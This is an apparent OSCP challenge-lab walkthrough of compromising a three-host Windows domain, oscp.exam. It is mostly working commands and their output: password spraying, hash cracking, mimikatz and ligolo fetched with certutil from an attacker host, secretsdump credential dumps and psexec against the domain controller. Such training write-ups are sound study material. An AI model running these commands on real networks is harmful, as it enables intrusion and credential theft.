Default credentials.
```
Eric.Wallows:EricLikesRunning800
```

## .153

Start `192.168.135.153`

| Port        | Service |
| ----------- | ------- |
| 22          | SSH     |
| 135         | MSRPC   |
| 139         | SMB     |
| 445         | SMB     |
| 5985,5986   | wsman   |
| 49664-47001 | rpc     |

Did the generic smb enumeration. Check shares and add hosts.
```
└─$ netexec smb 192.168.135.153 -u Eric.Wallows -p 'EricLikesRunning800'                                            
SMB         192.168.135.153 445    MS01             [*] Windows 10 / Server 2019 Build 19041 x64 (name:MS01) (domain:oscp.exam) (signing:False) (SMBv1:False)
SMB         192.168.135.153 445    MS01             [+] oscp.exam\Eric.Wallows:EricLikesRunning800 

┌──(kali㉿kali)-[~/offsec/challengelab/OSCPC/AD]
└─$ netexec smb 192.168.135.153 -u Eric.Wallows -p 'EricLikesRunning800' --shares
SMB         192.168.135.153 445    MS01             [*] Windows 10 / Server 2019 Build 19041 x64 (name:MS01) (domain:oscp.exam) (signing:False) (SMBv1:False)
SMB         192.168.135.153 445    MS01             [+] oscp.exam\Eric.Wallows:EricLikesRunning800 
SMB         192.168.135.153 445    MS01             [*] Enumerated shares
SMB         192.168.135.153 445    MS01             Share           Permissions     Type       Remark
SMB         192.168.135.153 445    MS01             -----           -----------     ----       ------
SMB         192.168.135.153 445    MS01             ADMIN$                          DISKTREE   Remote Admin
SMB         192.168.135.153 445    MS01             C$                              DISKTREE   Default share
SMB         192.168.135.153 445    MS01             IPC$            READ            IPC        Remote IPC
SMB         192.168.135.153 445    MS01             setup           READ            DISKTREE   

┌──(kali㉿kali)-[~/offsec/challengelab/OSCPC/AD]
└─$ netexec smb 192.168.135.153 -u Eric.Wallows -p 'EricLikesRunning800' --generate-hosts-file host
SMB         192.168.135.153 445    MS01             [*] Windows 10 / Server 2019 Build 19041 x64 (name:MS01) (domain:oscp.exam) (signing:False) (SMBv1:False)
SMB         192.168.135.153 445    MS01             [+] oscp.exam\Eric.Wallows:EricLikesRunning800 

┌──(kali㉿kali)-[~/offsec/challengelab/OSCPC/AD]
└─$ ls
host

┌──(kali㉿kali)-[~/offsec/challengelab/OSCPC/AD]
└─$ cat host          
192.168.135.153     MS01.oscp.exam MS01

┌──(kali㉿kali)-[~/offsec/challengelab/OSCPC/AD]
└─$ sudo nano /etc/hosts                                        
[sudo] password for kali: 

┌──(kali㉿kali)-[~/offsec/challengelab/OSCPC/AD]
└─$ impacket-smbclient oscp.exam/Eric.Wallows:'EricLikesRunning800'@192.168.135.153                               
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

Type help for list of commands
# use setup
# ls
drw-rw-rw-          0  Mon Nov 14 09:28:29 2022 .
drw-rw-rw-          0  Mon Nov 14 09:28:29 2022 ..
-rw-rw-rw-     441224  Mon Nov 14 09:28:29 2022 Autologon64.exe
-rw-rw-rw-        487  Fri Nov 11 02:21:14 2022 clean.ps1
-rw-rw-rw-  261082544  Thu Nov 10 06:11:00 2022 sql.exe
-rw-rw-rw-  709679272  Thu Nov 10 05:30:43 2022 studio.exe
# 
```

Login with evilwinrm. Looks like we need to elevate our privileges.
```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPC/AD]
└─$ netexec winrm 192.168.135.153 -u Eric.Wallows -p 'EricLikesRunning800'                           
WINRM       192.168.135.153 5985   MS01             [*] Windows 10 / Server 2019 Build 19041 (name:MS01) (domain:oscp.exam) 
WINRM       192.168.135.153 5985   MS01             [+] oscp.exam\Eric.Wallows:EricLikesRunning800 (Pwn3d!)
                                                                                                                                                            
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPC/AD]
└─$ evil-winrm -i 192.168.135.153 -u Eric.Wallows -p 'EricLikesRunning800'
                                        
Evil-WinRM shell v3.9
                                        
Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline
                                        
Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion
                                        
Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\eric.wallows\Documents> ls
*Evil-WinRM* PS C:\Users\eric.wallows\Documents> whoami /all

USER INFORMATION
----------------

User Name         SID
================= ==============================================
oscp\eric.wallows S-1-5-21-2610934713-1581164095-2706428072-7101


GROUP INFORMATION
-----------------

Group Name                             Type             SID          Attributes
====================================== ================ ============ ==================================================
Everyone                               Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
BUILTIN\Remote Management Users        Alias            S-1-5-32-580 Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                          Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NETWORK                   Well-known group S-1-5-2      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users       Well-known group S-1-5-11     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization         Well-known group S-1-5-15     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication       Well-known group S-1-5-64-10  Mandatory group, Enabled by default, Enabled group
Mandatory Label\Medium Mandatory Level Label            S-1-16-8192


PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                          State
============================= ==================================== =======
SeShutdownPrivilege           Shut down the system                 Enabled
SeChangeNotifyPrivilege       Bypass traverse checking             Enabled
SeUndockPrivilege             Remove computer from docking station Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set       Enabled
SeTimeZonePrivilege           Change the time zone                 Enabled


USER CLAIMS INFORMATION
-----------------------

User claims unknown.

Kerberos support for Dynamic Access Control on this device has been disabled.
```

Through manual enumeration we find a suspicious looking tool.
```
*Evil-WinRM* PS C:\Users\eric.wallows\Documents> Get-ChildItem -Path C:\Users -Include *.txt,*.pdf,*.xls,*.xlsx,*.doc*,*.log,*.ps1,*.kdbx,*.exe -File -Recurse -ErrorAction SilentlyContinue
    Directory: C:\Users\eric.wallows


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----        11/21/2022   4:49 AM        6102702 admintool.exe

*Evil-WinRM* PS C:\Users\eric.wallows> ./admintool.exe admin
Enter administrator password:
admintool.exe : thread 'main' panicked at 'called `Option::unwrap()` on a `None` value', src/main.rs:75:20
    + CategoryInfo          : NotSpecified: (thread 'main' p...c/main.rs:75:20:String) [], RemoteException
    + FullyQualifiedErrorId : NativeCommandError
```

Command not running right in evil-winrm so I switched to ssh. 
```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPC/AD]
└─$ ssh eric.wallows@192.168.135.153
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
eric.wallows@192.168.135.153's password: 
Microsoft Windows [Version 10.0.19044.2251]
(c) Microsoft Corporation. All rights reserved.
                                               
oscp\eric.wallows@MS01 C:\Users\eric.wallows>ls
'ls' is not recognized as an internal or external command,
operable program or batch file.                           
                                                          
oscp\eric.wallows@MS01 C:\Users\eric.wallows>powershell   
Windows PowerShell                                          
Copyright (C) Microsoft Corporation. All rights reserved.   
                                                            
Try the new cross-platform PowerShell https://aka.ms/pscore6

PS C:\Users\eric.wallows> ./admintool.exe whoami
Enter administrator password:
admin
thread 'main' panicked at 'assertion failed: `(left == right)`                                
  left: `"21232f297a57a5a743894a0e4a801fc3"`,                                                 
 right: `"05f8ba9f047f799adbea95a16de2ef5d"`: Wrong administrator password!', src/main.rs:78:5
note: run with `RUST_BACKTRACE=1` environment variable to display a backtrace      
```

We have a weird error message which says the left should equate the right. We run the right through crackstation and obtain `December31` as password.
```
|Hash|Type|Result|
|---|---|---|
|05f8ba9f047f799adbea95a16de2ef5d|md5|December31|
```

We realised we can't use the admintool to do commands so we tried to ssh into administrator with `administrator:December31` creds.
```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPC/AD]
└─$ ssh administrator@192.168.135.153
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
administrator@192.168.135.153's password: December31
```

Inside we found another password in powershell history. We also added eric.wallows to local admin.
```
PS C:\Users\Administrator> Get-History
PS C:\Users\Administrator> (Get-PSReadlineOption).HistorySavePath
C:\Users\Administrator\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
PS C:\Users\Administrator> type $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
C:\users\support\admintool.exe hghgib6vHT3bVWf cmd
C:\users\support\admintool.exe cmd
shutdown /r /t 7
Get-History
(Get-PSReadlineOption).HistorySavePath
type $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt

PS C:\Users\Administrator> net localgroup Administrators eric.wallows /add 
The command completed successfully.
```

Run mimikatz.exe and impacket-secretsdump.
```
certutil -urlcache -f http://192.168.45.161/mimikatz.exe m.exe
./m.exe
mimikatz # privilege::debug
mimikatz # sekurlsa::logonPasswords
mimikatz # lsadump::sam
```

```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPC/AD]
└─$ impacket-secretsdump oscp.exam/Eric.Wallows:'EricLikesRunning800'@192.168.135.153
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] Service RemoteRegistry is in stopped state
[*] Service RemoteRegistry is disabled, enabling it
[*] Starting service RemoteRegistry
[*] Target system bootKey: 0xa5403534b0978445a2df2d30d19a7980
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:3c4495bbd678fac8c9d218be4f2bbc7b:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:11ba4cb6993d434d8dbba9ba45fd9011:::
Mary.Williams:1002:aad3b435b51404eeaad3b435b51404ee:9a3121977ee93af56ebd0ef4f527a35e:::
support:1003:aad3b435b51404eeaad3b435b51404ee:d9358122015c5b159574a88b3c0d2071:::
cloudbase-init:1004:aad3b435b51404eeaad3b435b51404ee:bdacf7620cd861ca3990c885d868e068:::
Admin:1005:aad3b435b51404eeaad3b435b51404ee:9c1206b8aac56a3af3314d960a3d7110:::
[*] Dumping cached domain logon information (domain/username:hash)
OSCP.EXAM/eric.wallows:$DCC2$10240#eric.wallows#28c1cc0c4fa49db338857157d3aded70: (2025-02-03 21:14:27+00:00)
OSCP.EXAM/Administrator:$DCC2$10240#Administrator#a3a38f45ff2adaf28e945577e9e2b57a: (2022-11-10 10:06:42+00:00)
OSCP.EXAM/web_svc:$DCC2$10240#web_svc#130379745455ae62bbf41faa0572f6d3: (2022-11-14 08:58:38+00:00)
[*] Dumping LSA Secrets
[*] $MACHINE.ACC 
OSCP\MS01$:aes256-cts-hmac-sha1-96:106d6ff02f7353f72d629aa797c6b225458c685923c9c2c06b54e3341f56bf3e
OSCP\MS01$:aes128-cts-hmac-sha1-96:a0a09b4e793f02e6a3060e45c69684b3
OSCP\MS01$:des-cbc-md5:5d257546ea311acb
OSCP\MS01$:plain_password_hex:47133d181c9dc85079da8cf3a71afc51f2dcf9df402f9b2fe9ece54f56175286acf19a10ab30358ba5a2c54b05d6e3a41cfb6635c599dcdfacddeeab056eac7968f85cbbcf74872be0343f4e296980f756d2bf85e27404ec05532f007d984a4843d05324fbb295ec6287005aee6f792f9110856f119d90ac890f23ae91b1cc427906e577f404f04fbed76cd1d984943db2812e928404be049ea207bcf3dbc23e5006c2fa2215d8438718e5c795f5efe8ad00bf1de6bff0cc9b8cf2fc5296fbc4a3ccef501eb65dee3af0cd67325120880e8f3f88555117070cc18abaf00f8d13c36ab3865077d61136691866b51da173
OSCP\MS01$:aad3b435b51404eeaad3b435b51404ee:fc7c8431a3fa6d042828a5d1b49fe1ab:::
[*] DefaultPassword 
oscp.exam\celia.almeda:7k8XHk3dMtmpnC7
[*] DPAPI_SYSTEM 
dpapi_machinekey:0x14cc9accbb06d4af8f07295749933b06cf0d6dfd
dpapi_userkey:0x4c31eb802e3529d34f198a0473a6745cf5948527
[*] NL$KM 
 0000   F1 9F 8D 0A 3D 6B 2D 13  69 96 2E 4C 32 4D C3 66   ....=k-.i..L2M.f
 0010   D5 36 97 AB 1F 0B F2 38  11 3E DF 05 AE DF 31 70   .6.....8.>....1p
 0020   C0 E3 97 A0 08 31 A9 2A  E3 88 48 DD 2C 88 86 56   .....1.*..H.,..V
 0030   83 C9 79 90 03 D5 9D 28  C1 BE 33 D6 0E 7B B7 9B   ..y....(..3..{..
NL$KM:f19f8d0a3d6b2d1369962e4c324dc366d53697ab1f0bf238113edf05aedf3170c0e397a00831a92ae38848dd2c88865683c9799003d59d28c1be33d60e7bb79b
[*] _SC_cloudbase-init 
cloudbase-init:MmAGTa0C9JW09dqMbIIq
[*] Cleaning up... 
[*] Stopping service RemoteRegistry
[*] Restoring the disabled state for service RemoteRegistry

┌──(kali㉿kali)-[~/offsec/challengelab/OSCPC/AD]
└─$ nano mary.hash                                                                                 
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPC/AD]
└─$ john --format=nt -w=/usr/share/wordlists/rockyou.txt mary.hash 
Using default input encoding: UTF-8
Loaded 1 password hash (NT [MD4 256/256 AVX2 8x3])
Warning: no OpenMP support for this hash type, consider --fork=4
Press 'q' or Ctrl-C to abort, almost any other key for status
0g 0:00:00:00 DONE (2026-12-12 12:56) 0g/s 21093Kp/s 21093Kc/s 21093KC/s  _ 09..*7¡Vamos!
Session completed. 
```

So far in our creds.txt, we have
```
administrator:December31
Eric.Wallows:EricLikesRunning800
celia.almeda:7k8XHk3dMtmpnC7
:hghgib6vHT3bVWf
```
and mandy.williams hash which we can't crack.

We can set up ligolo right now.
```
# On kali
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up
./proxy -selfcert

# On windows target machine
certutil -urlcache -split -f http://192.168.45.161/agent.exe agent.exe
./agent.exe -connect 192.168.45.161:11601 -ignore-cert
```

```
# On kali
ligolo-ng proxy consoleCopy
session
start

## New kali session 
sudo ip route add 172.16.247.0/24 dev ligolo
```

## .154
| Port        | Service |
| ----------- | ------- |
| 135         | MSRPC   |
| 139, 445    | SMB     |
| 1433        | ms-sql  |
| 5040        | unknown |
| 49664-47001 | rpc     |

Credspray on smb.
```
========== Testing protocol: smb ==========

[*] Testing: smb | Auth: Domain
[CMD] nxc smb 10.10.135.154 -u /tmp/tmp.rEnS43la0A -p /tmp/tmp.gyGMPDnf1e  --continue-on-success
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
SMB         10.10.135.154   445    MS02             [*] Windows 10 / Server 2019 Build 19041 x64 (name:MS02) (domain:oscp.exam) (signing:False) (SMBv1:False
SMB         10.10.135.154   445    MS02             [-] oscp.exam\administrator:December31 STATUS_LOGON_FAILURE 
SMB         10.10.135.154   445    MS02             [-] oscp.exam\Eric.Wallows:December31 STATUS_LOGON_FAILURE 
SMB         10.10.135.154   445    MS02             [-] oscp.exam\celia.almeda:December31 STATUS_LOGON_FAILURE 
SMB         10.10.135.154   445    MS02             [-] oscp.exam\administrator:EricLikesRunning800 STATUS_LOGON_FAILURE 
SMB         10.10.135.154   445    MS02             [+] oscp.exam\Eric.Wallows:EricLikesRunning800 
SMB         10.10.135.154   445    MS02             [-] oscp.exam\celia.almeda:EricLikesRunning800 STATUS_LOGON_FAILURE 
SMB         10.10.135.154   445    MS02             [-] oscp.exam\administrator:7k8XHk3dMtmpnC7 STATUS_LOGON_FAILURE 
SMB         10.10.135.154   445    MS02             [-] oscp.exam\celia.almeda:7k8XHk3dMtmpnC7 STATUS_ACCOUNT_DISABLED 
SMB         10.10.135.154   445    MS02             [-] oscp.exam\administrator:hghgib6vHT3bVWf STATUS_LOGON_FAILURE 
SMB         10.10.135.154   445    MS02             [-] oscp.exam\celia.almeda:hghgib6vHT3bVWf STATUS_LOGON_FAILURE 
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━


[*] Testing: smb | Auth: Local
[CMD] nxc smb 10.10.135.154 -u /tmp/tmp.rEnS43la0A -p /tmp/tmp.gyGMPDnf1e --local-auth --continue-on-success
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
SMB         10.10.135.154   445    MS02             [*] Windows 10 / Server 2019 Build 19041 x64 (name:MS02) (domain:MS02) (signing:False) (SMBv1:False)
SMB         10.10.135.154   445    MS02             [-] MS02\administrator:December31 STATUS_LOGON_FAILURE 
SMB         10.10.135.154   445    MS02             [-] MS02\Eric.Wallows:December31 STATUS_LOGON_FAILURE 
SMB         10.10.135.154   445    MS02             [-] MS02\celia.almeda:December31 STATUS_LOGON_FAILURE 
SMB         10.10.135.154   445    MS02             [-] MS02\administrator:EricLikesRunning800 STATUS_LOGON_FAILURE 
SMB         10.10.135.154   445    MS02             [-] MS02\Eric.Wallows:EricLikesRunning800 STATUS_LOGON_FAILURE 
SMB         10.10.135.154   445    MS02             [-] MS02\celia.almeda:EricLikesRunning800 STATUS_LOGON_FAILURE 
SMB         10.10.135.154   445    MS02             [-] MS02\administrator:7k8XHk3dMtmpnC7 STATUS_LOGON_FAILURE 
SMB         10.10.135.154   445    MS02             [-] MS02\Eric.Wallows:7k8XHk3dMtmpnC7 STATUS_LOGON_FAILURE 
SMB         10.10.135.154   445    MS02             [-] MS02\celia.almeda:7k8XHk3dMtmpnC7 STATUS_LOGON_FAILURE 
SMB         10.10.135.154   445    MS02             [+] MS02\administrator:hghgib6vHT3bVWf (Pwn3d!)
SMB         10.10.135.154   445    MS02             [-] MS02\Eric.Wallows:hghgib6vHT3bVWf STATUS_LOGON_FAILURE 
SMB         10.10.135.154   445    MS02             [-] MS02\celia.almeda:hghgib6vHT3bVWf STATUS_LOGON_FAILURE 
```

Generate host file to add to /etc/hosts.
```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPC/AD]
└─$ netexec smb 10.10.135.0/24 -u ''  -p '' --generate-hosts-file host 
SMB         10.10.135.152   445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:oscp.exam) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)                                                                                                                                 
SMB         10.10.135.154   445    MS02             [*] Windows 10 / Server 2019 Build 19041 x64 (name:MS02) (domain:oscp.exam) (signing:False) (SMBv1:False)
SMB         10.10.135.153   445    MS01             [*] Windows 10 / Server 2019 Build 19041 x64 (name:MS01) (domain:oscp.exam) (signing:False) (SMBv1:False)
SMB         10.10.135.152   445    DC01             [+] oscp.exam\: 
SMB         10.10.135.153   445    MS01             [-] oscp.exam\: STATUS_ACCESS_DENIED 
SMB         10.10.135.154   445    MS02             [-] oscp.exam\: STATUS_ACCESS_DENIED 
Running nxc against 256 targets ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:00

┌──(kali㉿kali)-[~/offsec/challengelab/OSCPC/AD]
└─$ cat host                                                          
192.168.135.153     MS01.oscp.exam MS01
10.10.135.152     DC01.oscp.exam oscp.exam DC01
10.10.135.154     MS02.oscp.exam MS02
10.10.135.153     MS01.oscp.exam MS01
```

Back to the cred spray. We can just use impacket-secretdump to check first.
```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPC/AD]
└─$ impacket-secretsdump administrator:'hghgib6vHT3bVWf'@10.10.135.154              
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] Service RemoteRegistry is in stopped state
[*] Service RemoteRegistry is disabled, enabling it
[*] Starting service RemoteRegistry
[*] Target system bootKey: 0xa18a0fe818752f8104cc06530826a6ff
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:507e8b20766f720619e9f33d73756b34:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:11ba4cb6993d434d8dbba9ba45fd9011:::
cloudbase-init:1003:aad3b435b51404eeaad3b435b51404ee:08643aa2ab1d89e8644b988477a4c29b:::
Admin:1004:aad3b435b51404eeaad3b435b51404ee:911f0bac75da4a9a4fce2736ff40bbc5:::
[*] Dumping cached domain logon information (domain/username:hash)
OSCP.EXAM/celia.almeda:$DCC2$10240#celia.almeda#cdfd82ed5ad093e2774bb0cb51805515: (2022-04-04 13:22:45+00:00)
OSCP.EXAM/Administrator:$DCC2$10240#Administrator#a3a38f45ff2adaf28e945577e9e2b57a: (2023-03-02 11:23:41+00:00)
[*] Dumping LSA Secrets
[*] $MACHINE.ACC 
OSCP\MS02$:aes256-cts-hmac-sha1-96:de1ac303d653d07e0eb2381ee46b3b81a212faba63eecee8c690365cda14face
OSCP\MS02$:aes128-cts-hmac-sha1-96:fba47f01d2554304e0ed64b171ea7b63
OSCP\MS02$:des-cbc-md5:26527c340e31e32f
OSCP\MS02$:plain_password_hex:7dad143d19f118245666d2306af3ba7d8924f79368a6058a17f152dfb9bc90540f1f041c34b0a1817618c73533700ad2c65bed940ab2c8d610ec61f958694aaee5cfe1ad6af3ffb70e09151f636bdf77fd0dcb3f3e526bcfbee769fcd2b192064b00710ce8249bfed114220f84861737b33029e872c7f8c74fe87deddb75eb7119e6479cd93d104bc6420e0281b41dda76d83ac5900fdb07758cede209325c0934b2142fa63ac8bccc32d3a8ef91475806355962c3fd67481196d3fa1aced76dc11df1b7557620a382e37ed7d715c14da00d246fc10ebe5c40cd4b9fc551fc93d2c06581d3b333a143d4d96a52ca89aa
OSCP\MS02$:aad3b435b51404eeaad3b435b51404ee:63e065506ef5fa9f110c8c826be5318d:::
[*] DefaultPassword 
OSCP.exam\Administrator:7Tg9M9MZbzAokR9
[*] DPAPI_SYSTEM 
dpapi_machinekey:0x2dc350e532db54afe63396a25cb08a5fe48296b1
dpapi_userkey:0xa2c59c408e141cdfba0e4540906885742b493ca4
[*] NL$KM 
 0000   F1 9F 8D 0A 3D 6B 2D 13  69 96 2E 4C 32 4D C3 66   ....=k-.i..L2M.f
 0010   D5 36 97 AB 1F 0B F2 38  11 3E DF 05 AE DF 31 70   .6.....8.>....1p
 0020   C0 E3 97 A0 08 31 A9 2A  E3 88 48 DD 2C 88 86 56   .....1.*..H.,..V
 0030   83 C9 79 90 03 D5 9D 28  C1 BE 33 D6 0E 7B B7 9B   ..y....(..3..{..
NL$KM:f19f8d0a3d6b2d1369962e4c324dc366d53697ab1f0bf238113edf05aedf3170c0e397a00831a92ae38848dd2c88865683c9799003d59d28c1be33d60e7bb79b
[*] _SC_cloudbase-init 
cloudbase-init:IRd1VlesIB09os8AYcFL
[*] Cleaning up... 
[*] Stopping service RemoteRegistry
[*] Restoring the disabled state for service RemoteRegistry
```
We get `Administrator:7Tg9M9MZbzAokR9`

## .152 

We are supposed to do bloodhound, kerberoast, asreproast against the DC but since we already got creds, we just skip and try credspray first.
```
========= Testing protocol: smb ==========

[*] Testing: smb | Auth: Domain
[CMD] nxc smb 10.10.135.152 -u /tmp/tmp.CwZncwlI68 -p /tmp/tmp.i5G6JycVyh  --continue-on-success
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
SMB         10.10.135.152   445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:oscp.exam) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)                                                                                                                                 
SMB         10.10.135.152   445    DC01             [-] oscp.exam\administrator:December31 STATUS_LOGON_FAILURE 
SMB         10.10.135.152   445    DC01             [-] oscp.exam\Eric.Wallows:December31 STATUS_LOGON_FAILURE 
SMB         10.10.135.152   445    DC01             [-] oscp.exam\celia.almeda:December31 STATUS_LOGON_FAILURE 
SMB         10.10.135.152   445    DC01             [-] oscp.exam\Administrator:December31 STATUS_LOGON_FAILURE 
SMB         10.10.135.152   445    DC01             [-] oscp.exam\administrator:EricLikesRunning800 STATUS_LOGON_FAILURE 
SMB         10.10.135.152   445    DC01             [+] oscp.exam\Eric.Wallows:EricLikesRunning800 
SMB         10.10.135.152   445    DC01             [-] oscp.exam\celia.almeda:EricLikesRunning800 STATUS_LOGON_FAILURE 
SMB         10.10.135.152   445    DC01             [-] oscp.exam\Administrator:EricLikesRunning800 STATUS_LOGON_FAILURE 
SMB         10.10.135.152   445    DC01             [-] oscp.exam\administrator:7k8XHk3dMtmpnC7 STATUS_LOGON_FAILURE 
SMB         10.10.135.152   445    DC01             [-] oscp.exam\celia.almeda:7k8XHk3dMtmpnC7 STATUS_ACCOUNT_DISABLED 
SMB         10.10.135.152   445    DC01             [-] oscp.exam\Administrator:7k8XHk3dMtmpnC7 STATUS_LOGON_FAILURE 
SMB         10.10.135.152   445    DC01             [-] oscp.exam\administrator:hghgib6vHT3bVWf STATUS_LOGON_FAILURE 
SMB         10.10.135.152   445    DC01             [-] oscp.exam\celia.almeda:hghgib6vHT3bVWf STATUS_LOGON_FAILURE 
SMB         10.10.135.152   445    DC01             [-] oscp.exam\Administrator:hghgib6vHT3bVWf STATUS_LOGON_FAILURE 
SMB         10.10.135.152   445    DC01             [+] oscp.exam\administrator:7Tg9M9MZbzAokR9 (Pwn3d!)
SMB         10.10.135.152   445    DC01             [-] oscp.exam\celia.almeda:7Tg9M9MZbzAokR9 STATUS_LOGON_FAILURE 
SMB         10.10.135.152   445    DC01             [+] oscp.exam\Administrator:7Tg9M9MZbzAokR9 (Pwn3d!)
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━


[*] Testing: smb | Auth: Local
[CMD] nxc smb 10.10.135.152 -u /tmp/tmp.CwZncwlI68 -p /tmp/tmp.i5G6JycVyh --local-auth --continue-on-success
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
SMB         10.10.135.152   445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:DC01) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)                                                                                                                                      
SMB         10.10.135.152   445    DC01             [-] DC01\administrator:December31 STATUS_LOGON_FAILURE 
SMB         10.10.135.152   445    DC01             [-] DC01\Eric.Wallows:December31 STATUS_LOGON_FAILURE 
SMB         10.10.135.152   445    DC01             [-] DC01\celia.almeda:December31 STATUS_LOGON_FAILURE 
SMB         10.10.135.152   445    DC01             [-] DC01\Administrator:December31 STATUS_LOGON_FAILURE 
SMB         10.10.135.152   445    DC01             [-] DC01\administrator:EricLikesRunning800 STATUS_LOGON_FAILURE 
SMB         10.10.135.152   445    DC01             [-] DC01\Eric.Wallows:EricLikesRunning800 STATUS_LOGON_FAILURE 
SMB         10.10.135.152   445    DC01             [-] DC01\celia.almeda:EricLikesRunning800 STATUS_LOGON_FAILURE 
SMB         10.10.135.152   445    DC01             [-] DC01\Administrator:EricLikesRunning800 STATUS_LOGON_FAILURE 
SMB         10.10.135.152   445    DC01             [-] DC01\administrator:7k8XHk3dMtmpnC7 STATUS_LOGON_FAILURE 
SMB         10.10.135.152   445    DC01             [-] DC01\Eric.Wallows:7k8XHk3dMtmpnC7 STATUS_LOGON_FAILURE 
SMB         10.10.135.152   445    DC01             [-] DC01\celia.almeda:7k8XHk3dMtmpnC7 STATUS_LOGON_FAILURE 
SMB         10.10.135.152   445    DC01             [-] DC01\Administrator:7k8XHk3dMtmpnC7 STATUS_LOGON_FAILURE 
SMB         10.10.135.152   445    DC01             [-] DC01\administrator:hghgib6vHT3bVWf STATUS_LOGON_FAILURE 
SMB         10.10.135.152   445    DC01             [-] DC01\Eric.Wallows:hghgib6vHT3bVWf STATUS_LOGON_FAILURE 
SMB         10.10.135.152   445    DC01             [-] DC01\celia.almeda:hghgib6vHT3bVWf STATUS_LOGON_FAILURE 
SMB         10.10.135.152   445    DC01             [-] DC01\Administrator:hghgib6vHT3bVWf STATUS_LOGON_FAILURE 
SMB         10.10.135.152   445    DC01             [-] DC01\administrator:7Tg9M9MZbzAokR9 STATUS_LOGON_FAILURE 
SMB         10.10.135.152   445    DC01             [-] DC01\Eric.Wallows:7Tg9M9MZbzAokR9 STATUS_LOGON_FAILURE 
SMB         10.10.135.152   445    DC01             [-] DC01\celia.almeda:7Tg9M9MZbzAokR9 STATUS_LOGON_FAILURE 
SMB         10.10.135.152   445    DC01             [-] DC01\Administrator:7Tg9M9MZbzAokR9 STATUS_LOGON_FAILURE 
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

```

We obtain root.
```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPC/AD]
└─$ impacket-psexec oscp.exam/administrator:'7Tg9M9MZbzAokR9'@10.10.135.152 
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 
```


### Some other stuff to try:
```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPC/AD]
└─$ faketime "$(ntpdate -q 10.10.135.152 | cut -d ' ' -f 1,2)" netexec ldap 10.10.135.152 -u Eric.Wallows -p 'EricLikesRunning800' --kerberoasting kerberoast.txt --asreproast asrep.txt
LDAP        10.10.135.152   389    DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:oscp.exam) (signing:None) (channel binding:No TLS cert)                                                                                                                                                
LDAP        10.10.135.152   389    DC01             [+] oscp.exam\Eric.Wallows:EricLikesRunning800 
LDAP        10.10.135.152   389    DC01             No entries found!
LDAP        10.10.135.152   389    DC01             [*] Skipping disabled account: krbtgt
LDAP        10.10.135.152   389    DC01             [*] Total of records returned 2
